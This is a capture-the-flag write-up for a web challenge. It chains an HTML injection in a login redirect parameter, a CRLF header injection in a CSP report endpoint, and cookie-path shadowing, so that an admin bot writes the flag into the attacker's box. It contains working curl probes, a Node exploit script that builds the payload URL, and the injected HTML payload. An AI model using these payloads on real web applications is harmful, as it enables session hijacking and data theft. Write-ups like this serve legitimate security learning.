# Think Outside The Box

## Summary

flag sits in box 3 of the admin, pushed at startup with isSet already true

```js
db.boxes.push({ boxId: 3, userId: adminId, isSet: true, boxValue: FLAG_VALUE });
```

and an admin session alone doesn't read it, every box route checks `entry.userId === req.user.id` and /readBoxData wants the bcrypt password of whoever is logged, for box 3 that's the admin password, which i don't have

## Code analysis

auth is just a `jwt` cookie (httpOnly, SameSite=Lax), nothing else, /login sets it on Path=/ because that's the express default and authenticate() takes the id from the token and reloads the user from the db

first weird thing in server.js, an admin-only route that gives the flag back in clear

```js
app.get('/boxDefaults', authenticate, (req, res) => {
    if (!req.user.isAdmin) {
        return res.status(403).send('This action requires an administrator');
    }
    return res.status(200).json({
        defaults: [
            { boxId: 0, boxValue: 'box-0 default content' },
            { boxId: 1, boxValue: 'box-1 default content' },
            { boxId: 2, boxValue: 'box-2 default content' },
            { boxId: 3, boxValue: FLAG_VALUE },
        ],
    });
});
```

who calls it? nobody except the "integrity check" button in boxes.html

```js
const u = await whoAmI();
step(`[/user]          -> ${u.status} ${JSON.stringify(u.data)}`);
if (u.status !== 200 || !u.data.user.isAdmin) {
  step('Identity check failed. This action requires an administrator.');
  return;
}

const d = await refreshBank();
step(`[/getBoxData]    -> ${d.status} ${JSON.stringify(d.data)}`);
const missing = (d.data.boxes || []).filter(b => !b.isSet).map(b => b.boxId);
...
const def = await api('/boxDefaults');
...
for (const boxId of missing) {
  const s = await api('/storeBox', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ boxId, boxValue: byId[boxId] }),
  });
```

that's 4 requests and the browser picks the cookie again for each of them, by path. the admin check is done one time at the start with /user, after it the front writes with /storeBox and just assumes it's still the same guy

so what if half of them leave with the admin cookie and the other half with mine? /user and /boxDefaults as admin, the check passes and i get the defaults. /getBoxData and /storeBox as me, the "missing" boxes become my 4 empty ones and byId[3], the flag, is written in my box 3, that one i can read with my own password

the browser is fine with two `jwt` at the same time as long as the path is different, and when a request matches both chrome puts the longest path first

```http
Cookie: jwt=<mine, Path=/getBoxData>; jwt=<admin, Path=/>
```

cookie-parser (cookie 0.7.2) keeps the first `jwt` it sees, so /getBoxData and /storeBox run on my token, while on /user and /boxDefaults only the admin one matches

except the app only ever sets it on /, so i had to plant one myself somehow

the bot is behind /sendAdminURL, same-origin urls only, and its code isn't in the zip

in the front i found one html sink, in login.html, once the login works the `redirect` param is dropped in innerHTML

```js
const dest = new URLSearchParams(location.search).get('redirect') || '/boxes.html';
const note = document.createElement('p');
note.innerHTML = `Logged in. <a href="${dest}">Continue</a>`;
```

no inline script with `default-src 'self'; style-src 'self' 'unsafe-inline'; report-uri /csp-report`, but i don't need js here, html is enough, an img or a meta to the same origin pass fine

then the report-uri caught my eye. /csp-report is nowhere in server.js, but on the challenge server it answers (it's the bit missing from the "partial source") and it puts the decoded url back in a header

```bash
~ ❯ curl -s -i -b jar.txt -c jar.txt "https://boxes.challsa.nitectf.com/csp-report?a=1&b=%22x" | grep -iE '^HTTP/1.1 [0-9]|x-reported|set-cookie|content-type'
HTTP/1.1 204 No Content
X-Reported-Value: /csp-report?a=1&b="x
```

the decoding happens before the header is written, which means a %0d%0a turns into a real CRLF and i get a header of my own

```bash
~ ❯ curl -s -i -b jar.txt -c jar.txt "https://boxes.challsa.nitectf.com/csp-report?q%0d%0aX-Probe:%20miau1" | grep -iaE '^HTTP/1.1 [0-9]|x-reported|x-probe|content-length'
HTTP/1.1 204 No Content
X-Probe: miau1
X-Reported-Value: /csp-report?q
```

a Set-Cookie with the path of my choice goes through the same way, curl even stores it

```bash
~ ❯ curl -s -i -b jar.txt -c jar.txt "https://boxes.challsa.nitectf.com/csp-report?q%0d%0aSet-Cookie:%20miau_t=1%3B%20Path=/getBoxData%3B%20Secure%3B%20HttpOnly%3B%20SameSite=Lax" | grep -iaE '^HTTP/1.1 [0-9]|set-cookie|x-reported'
HTTP/1.1 204 No Content
Set-Cookie: miau_t=1; Path=/getBoxData; Secure; HttpOnly; SameSite=Lax
X-Reported-Value: /csp-report?q
~ ❯ grep miau_t jar.txt
#HttpOnly_boxes.challsa.nitectf.com	FALSE	/getBoxData	TRUE	0	miau_t	1
```

same-origin GET, so an `<img src>` in the injection does the job and the bot browser keeps the cookie

## Exploitation

1. the bot opens my `login.html?redirect=...` and logs in as admin, its cookie goes on Path=/
2. my redirect breaks out of the href and adds an img to /csp-report carrying two Set-Cookie, `jwt=<my token>` on Path=/getBoxData and again on Path=/storeBox
3. the bot lands on /boxes.html and clicks the integrity check, /user and /boxDefaults leave as admin, /getBoxData and /storeBox as me
4. flag ends up in my box 3

there's a meta refresh to /boxes.html after 2 s too, in case the bot just clicks on the page it's already on

the url comes out of crlf.js

```js
const [origin, jwt, secure] = process.argv.slice(2);
const attrs = secure === '1' ? '; Secure; HttpOnly; SameSite=Lax' : '; HttpOnly; SameSite=Lax';
const cookies = ['/getBoxData', '/storeBox'].map((p) => `\r\nSet-Cookie: jwt=${jwt}; Path=${p}${attrs}`).join('');
const img = `/csp-report?r${encodeURIComponent(cookies)}`;
const inj = `/boxes.html"><img src="${img}"><meta http-equiv="refresh" content="2;url=/boxes.html"><span title="`;
process.stdout.write(`${origin}/login.html?redirect=${encodeURIComponent(inj)}`);
```

two layers of encoding on the img src, URLSearchParams peels one in the browser and the server decodes the other one, what's left is the CRLF

## Steps to reproduce

1. register, log in, 4 empty boxes and the integrity check refuses me, not admin

![boxes empty and integrity refused](img/boxes/screen1.png)

2. build the url with my token (httponly cookie, but /login gives the token back in its json too)

```bash
~ ❯ URL=$(node crlf.js https://boxes.challsa.nitectf.com "$TOK" 1)
```

open it yourself while logged in and you get what the bot will get, the broken image before Continue is my img to /csp-report, a 204 with the two Set-Cookie, and 2 s after the meta sends you on /boxes.html

![injected login](img/boxes/screen2.png)

3. give it to "Report a problem to admin"

![send to admin](img/boxes/screen3.png)

4. wait a few seconds, my 4 boxes come back set

```json
{"boxes":[{"boxId":0,"isSet":true},{"boxId":1,"isSet":true},{"boxId":2,"isSet":true},{"boxId":3,"isSet":true}]}
```

it's the integrity check of the admin that filled them with the defaults, then "Read box" on box 3 with my own password and the flag is there

![box 3](img/boxes/screen4.png)
